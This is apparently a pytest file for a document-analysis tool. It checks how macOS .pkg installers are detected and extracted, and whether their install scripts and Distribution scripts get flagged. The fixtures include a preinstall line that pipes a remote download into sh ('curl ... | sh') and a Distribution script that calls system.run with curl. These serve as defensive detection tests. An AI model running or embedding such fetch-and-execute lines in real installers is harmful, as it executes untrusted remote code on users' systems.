"""macOS installer packages (.pkg, XAR): detection, extraction through 7-Zip and the install-time findings."""
from __future__ import annotations

import gzip
import shutil
import zipfile
from pathlib import Path

import pytest

from docutracex import macpkg, nested, unlock

ROOT = Path(__file__).resolve().parent.parent
SAMPLE = "installers/sample_macos_pkg_install_scripts.pkg"


def _sample(tmp_path: Path) -> Path:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        data = z.read(SAMPLE, pwd=b"infected")
    p = tmp_path / "FacturaSync.pkg"
    p.write_bytes(data)
    return p


def test_kind_and_detect(tmp_path: Path) -> None:
    pkg = _sample(tmp_path)
    assert pkg.read_bytes()[:4] == b"xar!"
    assert nested._kind(pkg, "noext") == "archive"
    assert unlock.detect(pkg)["kind"] == "7zip:xar"
    cpio = tmp_path / "Scripts"
    cpio.write_bytes(b"070707" + b"0" * 70)
    assert nested._kind(cpio, cpio.name) == "archive"
    assert unlock.detect(cpio)["kind"] == "7zip:cpio"


def test_findings_unit(tmp_path: Path) -> None:
    pre = tmp_path / "preinstall"
    pre.write_text("#!/bin/sh\ncurl -s https://x.example/a | sh\n")
    f = macpkg.findings([("preinstall", str(pre)), ("postinstall", str(pre))], "nested:Scripts", "Scripts")
    assert [x["rule"] for x in f] == ["pkg_install_scripts"]
    assert "postinstall, preinstall" in f[0]["detail"]
    # the same names in any other archive are not a package's install scripts
    assert macpkg.findings([("preinstall", str(pre))], "nested:x.zip", "x.zip") == []
    dist = tmp_path / "Distribution"
    dist.write_text('<installer-gui-script><script>system.run("/bin/sh", "-c", "curl x");</script>'
                    '<pkg-ref id="example.a"/></installer-gui-script>')
    info = tmp_path / "PackageInfo"
    info.write_text('<pkg-info identifier="example.a" install-location="/"><scripts>'
                    '<preinstall file="./preinstall"/></scripts></pkg-info>')
    rules = {x["rule"]: x for x in macpkg.findings([("Distribution", str(dist)), ("PackageInfo", str(info))],
                                                   "nested:a.pkg", "a.pkg")}
    assert rules["pkg_distribution_script"]["severity"] == "high"
    assert "example.a" in rules["pkg_info"]["detail"]


@pytest.mark.skipif(not (shutil.which("7z") or shutil.which("7zz")), reason="needs 7-Zip")
def test_sample_extracts(tmp_path: Path) -> None:
    pkg = _sample(tmp_path)
    rec = unlock.extract_archive(pkg, tmp_path / "out", [])
    names = {Path(e["name"]).name for e in rec["entries"] if e.get("file")}
    assert {"Distribution", "PackageInfo", "Scripts", "Payload"} <= names
    rules = {f["rule"] for f in macpkg.findings([(e["name"], e.get("file")) for e in rec["entries"]],
                                               "nested:pkg", pkg.name)}
    assert {"pkg_distribution_script", "pkg_info"} <= rules
    scripts = next(Path(e["file"]) for e in rec["entries"] if Path(e["name"]).name == "Scripts")
    raw = tmp_path / "Scripts.cpio"
    raw.write_bytes(gzip.decompress(scripts.read_bytes()))
    rec2 = unlock.extract_archive(raw, tmp_path / "s", [])
    ents = [(e["name"], e.get("file")) for e in rec2["entries"]]
    assert {"preinstall", "postinstall"} <= {Path(n).name for n, _f in ents}
    assert [f["rule"] for f in macpkg.findings(ents, "nested:Scripts", "Scripts")] == ["pkg_install_scripts"]
